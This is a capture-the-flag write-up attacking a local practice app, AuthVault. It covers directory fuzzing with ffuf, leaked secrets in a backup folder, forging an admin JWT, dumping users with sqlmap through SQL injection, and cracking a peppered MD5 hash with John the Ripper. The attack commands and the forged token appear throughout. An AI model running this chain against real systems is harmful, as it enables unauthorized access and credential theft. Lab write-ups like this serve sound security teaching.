Writeup for https://github.com/MrFo2sh/SW-SEC-section-11/tree/main

### Recon
First I opened the IP at http://127.0.0.1:4000
![screenshot](images/Pasted%20image%2020261128231258.png)

tried to login with random credentials but it gives the same error every time `401 `

`Request:`
```http
POST /api/login HTTP/1.1
Host: 127.0.0.1:4000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:161.0) Gecko/20100101 Firefox/161.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: http://127.0.0.1:4000/
Content-Type: application/json
Content-Length: 39
Origin: http://127.0.0.1:4000
Connection: keep-alive
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
DNT: 1
Sec-GPC: 1
Priority: u=0

{"username":"hello","password":"hello"}
```

`Response:`
```http
HTTP/1.1 401 Unauthorized
Content-Type: application/json; charset=utf-8
Content-Length: 31
ETag: W/"1f-GRJaMjBkGjfkfZSqZKXsmyEPmpI"
Date: Sat, 28 Nov 2026 21:14:00 GMT
Connection: keep-alive
Keep-Alive: timeout=5

{"error":"invalid credentials"}
```

I made a simple fuzzing using `dir-list.txt`

```bash
ffuf -u http://127.0.0.1:4000/FUZZ -w dir-list.txt
```

![screenshot](images/Pasted%20image%2020261128224920.png)
Found  two endpoints `dev/backup` `api-docs`

`api-docs` needs authentication to access it since it gave me `Status: 401`

so i tried `dev/backup` 
![screenshot](images/Pasted%20image%2020261128225116.png)
This is information disclosure since it gave me important files

`auth.js:` 
```js
'use strict';
// AuthVault — password + token helpers.  *** BACKUP COPY — do not deploy ***
const crypto = require('crypto');
const { JWT_SECRET, PASSWORD_PEPPER } = require('./config');

// Passwords are stored as md5(pepper + password). The pepper lives in config.js.
function hashPassword(pw) {
  return crypto.createHash('md5').update(PASSWORD_PEPPER + pw).digest('hex');
}

// Session tokens are HS256 JWTs signed with JWT_SECRET.
function issueToken(user) {
  const header = Buffer.from(JSON.stringify({ alg: 'HS256', typ: 'JWT' })).toString('base64url');
  const body = Buffer.from(JSON.stringify({ sub: user.id, username: user.username, role: user.role })).toString('base64url');
  const data = header + '.' + body;
  const sig = crypto.createHmac('sha256', JWT_SECRET).update(data).digest('base64url');
  return data + '.' + sig;
}

module.exports = { hashPassword, issueToken };
```

`config.js:'
```js
'use strict';
// AuthVault application configuration.
// NOTE(dev): move these to environment variables before production — do NOT ship secrets in source!
// staging flag: FLAG{misconfig_exposed_config}
module.exports = {
  JWT_SECRET: 'authvault-staging-signing-key-2026',
  PASSWORD_PEPPER: 'p3pp3r_v1_authvault',
  // leftover DB connection string from the old hosted build (kept for reference; not used by this box)
  DB_URL: 'postgres://authvault_app:S3rv3rSide!2025@db-internal.authvault.local:5432/authvault',
};
```

`notes.txt:`
```txt
AuthVault deployment notes
--------------------------
- Swagger / OpenAPI is still served at /api-docs (admin only) -- TODO: disable before production.
- The admin search endpoint builds SQL from the q parameter (handy for support). Review before launch.
- TODO: move JWT_SECRET and PASSWORD_PEPPER out of config.js into environment variables.
- TODO: delete this /dev/backup folder from the web root!
```

`package.json:`
```json
{
  "name": "authvault",
  "version": "1.4.0",
  "private": true,
  "description": "AuthVault - team credential storage",
  "main": "server.js",
  "dependencies": {
    "better-sqlite3": "^11.3.0",
    "express": "^4.19.2"
  }
}
```

from `auth.js` & `config.js` 

`config.js` revealed the First flag: **`FLAG{misconfig_exposed_config}`**

The `auth.js` file revealed that passwords are hashed using MD5 with a static pepper:
```js
crypto.createHash('md5')
  .update(PASSWORD_PEPPER + pw)
  .digest('hex');
```

<font color="#ffffff">This revealed several security weaknesses:</font>

- MD5 is a fast hashing algorithm and is unsuitable for password storage because it allows attackers to test large numbers of password guesses very quickly.
    
- The pepper is hardcoded in the application configuration rather than being stored separately in a secure secret-management system.
    
- Once the configuration file was exposed, the pepper was compromised, making offline password cracking easier.

The same file revealed that authentication tokens use the HS256 signing algorithm.

The application constructs JWTs containing three claims:

- `sub`: User ID.
    
- `username`: Username.
    
- `role`: User role.

The token signature is generated using the `JWT_SECRET` from `config.js`.

This was particularly important because HS256 uses a shared secret for signing and verification. Since the secret was exposed, an attacker could generate valid JWT signatures and forge tokens containing arbitrary claims, including an administrative role.
The `config.js` file contained hardcoded credentials and secrets:

|Configuration|Value|Security Impact|
|---|---|---|
|`JWT_SECRET`|`authvault-staging-signing-key-2026`|Allowed JWT forgery|
|`PASSWORD_PEPPER`|`p3pp3r_v1_authvault`|Enabled offline password cracking|
|`DB_URL`|PostgreSQL connection string|Exposed potentially sensitive database credentials and infrastructure details|

The configuration file also contained an explicit developer warning stating that secrets should be moved to environment variables before production deployment.

### Impact
So first i tried to forge the JWT token to try to open `api-docs` from the information i got from `auth.js`
![screenshot](images/Pasted%20image%2020261128232151.png)

I forged it through https://www.jwt.io/

The token I got is `eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxIiwibmFtZSI6ImFkbWluIiwicm9sZSI6ImFkbWluIn0.Rqbsw_Ijy-qJvtV8O4YBhqVzOYkEfbfr61o3tKsnQtM`

i tried it 
Before (without the token):
![screenshot](images/Pasted%20image%2020261128233501.png)

After( with the token):
![screenshot](images/Pasted%20image%2020261128233555.png)
Gave me: 
```json
{

  "openapi": "3.0.0",

  "info": {

    "title": "AuthVault Internal API",

    "version": "1.4.0",

    "description": "Internal docs — FLAG{misconfig_swagger_exposed}"

  },

  "paths": {

    "/api/admin/users": {

      "get": {

        "summary": "List all users"

      }

    },

    "/api/admin/search": {

      "get": {

        "summary": "Search users by display name",

        "parameters": [

          {

            "name": "q",

            "in": "query",

            "required": true,

            "schema": {

              "type": "string"

            },

            "description": "Matched with LIKE %q% against display_name"

          }

        ]

      }

    }

  }

}
```

Second Flag: **`FLAG{misconfig_swagger_exposed}`**

Since I'm in as an admin and we are in a **REST API** environment i try basic admin endpoint
![screenshot](images/Pasted%20image%2020261128233648.png)
Third Flag: **`FLAG{crypto_jwt_forge_admin}`**
Also tried endpoint fuzzing with the token 
Made a file with nano called `req.txt`
![screenshot](images/Pasted%20image%2020261128233937.png)
Started fuzzing using ffuf with the given wordlist `dir-list.txt`
```bash
ffuf -request req.txt -request-proto http -w dir-list.txt:FUZZ
```

![screenshot](images/Pasted%20image%2020261128234353.png)

Got only `/api/admin`. I already tried it 

Now let's use the information inside it; we have two more endpoints `/api/admin/search` `/api/admin/users` 

tried `/api/admin/users` first
![screenshot](images/Pasted%20image%2020261129003623.png)
Gave me usernames alongside their roles and ids
```json
{

  "users": [

    {

      "id": 1,

      "username": "admin",

      "display_name": "Site Administrator",

      "role": "admin"

    },

    {

      "id": 2,

      "username": "mjones",

      "display_name": "Marcus Jones (Finance)",

      "role": "user"

    },

    {

      "id": 3,

      "username": "alice",

      "display_name": "Alice Turner",

      "role": "user"

    },

    {

      "id": 4,

      "username": "bob",

      "display_name": "Bob Reyes",

      "role": "user"

    },

    {

      "id": 5,

      "username": "support",

      "display_name": "Support Desk",

      "role": "support"

    }

  ]

}
```

I noticed `/search` has a parameter `q` so we will use it like this 
`/api/admin/search?q=hi`  

![screenshot](images/Pasted%20image%2020261128234959.png)So since it's really searching, I will try to find an SQLi in it.

![screenshot](images/Pasted%20image%2020261128235105.png)I used single quote and it gave me a `500 Internal Server Error`, so I think there exists an SQLi
let's try sqlmap
first i made a file with the request in `sqlrequest.txt`
![screenshot](images/Pasted%20image%2020261128235341.png)

I used 
```bash
sqlmap -r sqlrequest.txt --dump --level=5 --level=3 --batch
```
It was a UNION-based SQL injection 
![screenshot](images/Pasted%20image%2020261128235818.png)
Fourth Flag:**`FLAG{sqli_user_table_dump}`**
I also found some users with their password hashes
It's explicitly an `md5` so i know how i will break it

I already know from `auth.js`
It uses this algorithm : \[ Hash = MD5(Pepper + Password) \]
```js
function hashPassword(pw) {
  return crypto.createHash('md5')
    .update(PASSWORD_PEPPER + pw)
    .digest('hex');
}
```

In `config.js` it gave me the used pepper
```js
PASSWORD_PEPPER = 'p3pp3r_v1_authvault'
```

So it acts like this 
If the password was `hello` --> `p3pp3r_v1_authvaulthello`
then `MD5(p3pp3r_v1_authvaulthello)` --> The hash

we will use john the ripper to crack this

I put the hashes in a file 
![screenshot](images/Pasted%20image%2020261129001306.png)

But John cracks the hashes this format 
`user1:$dynamic_4$(The MD5 Hash)$(The pepper)`
Breaking that down:

- `$dynamic_4$` — tells john which construction to use
- next field — the 32-hex-char MD5 hash you extracted
- `$` separator
- last field — the pepper string
- 
So i transformed it to this 
![screenshot](images/Pasted%20image%2020261129002948.png)

now lets use john the ripper 
`john --format=dynamic_4 --wordlist=/home/zgxed/rockyou.txt john-input.txt`
then `john --show --format=dynamic_4 john-input.txt`
![screenshot](images/Pasted%20image%2020261129003053.png)it cracked a hash and gave me credentials 
mjones: sunshine

let's try these credentials 
![screenshot](images/Pasted%20image%2020261129003241.png)Fifth and final flag: **`FLAG{crypto_weak_hash_cracked}`**

### Findings
#### Flags
1. FLAG{misconfig_exposed_config}`
2. FLAG{misconfig_swagger_exposed}
3. FLAG{crypto_jwt_forge_admin}
4. FLAG{sqli_user_table_dump}
5. FLAG{crypto_weak_hash_cracked}

#### Credentials
Username: `mjones` Password: `sunshine` 
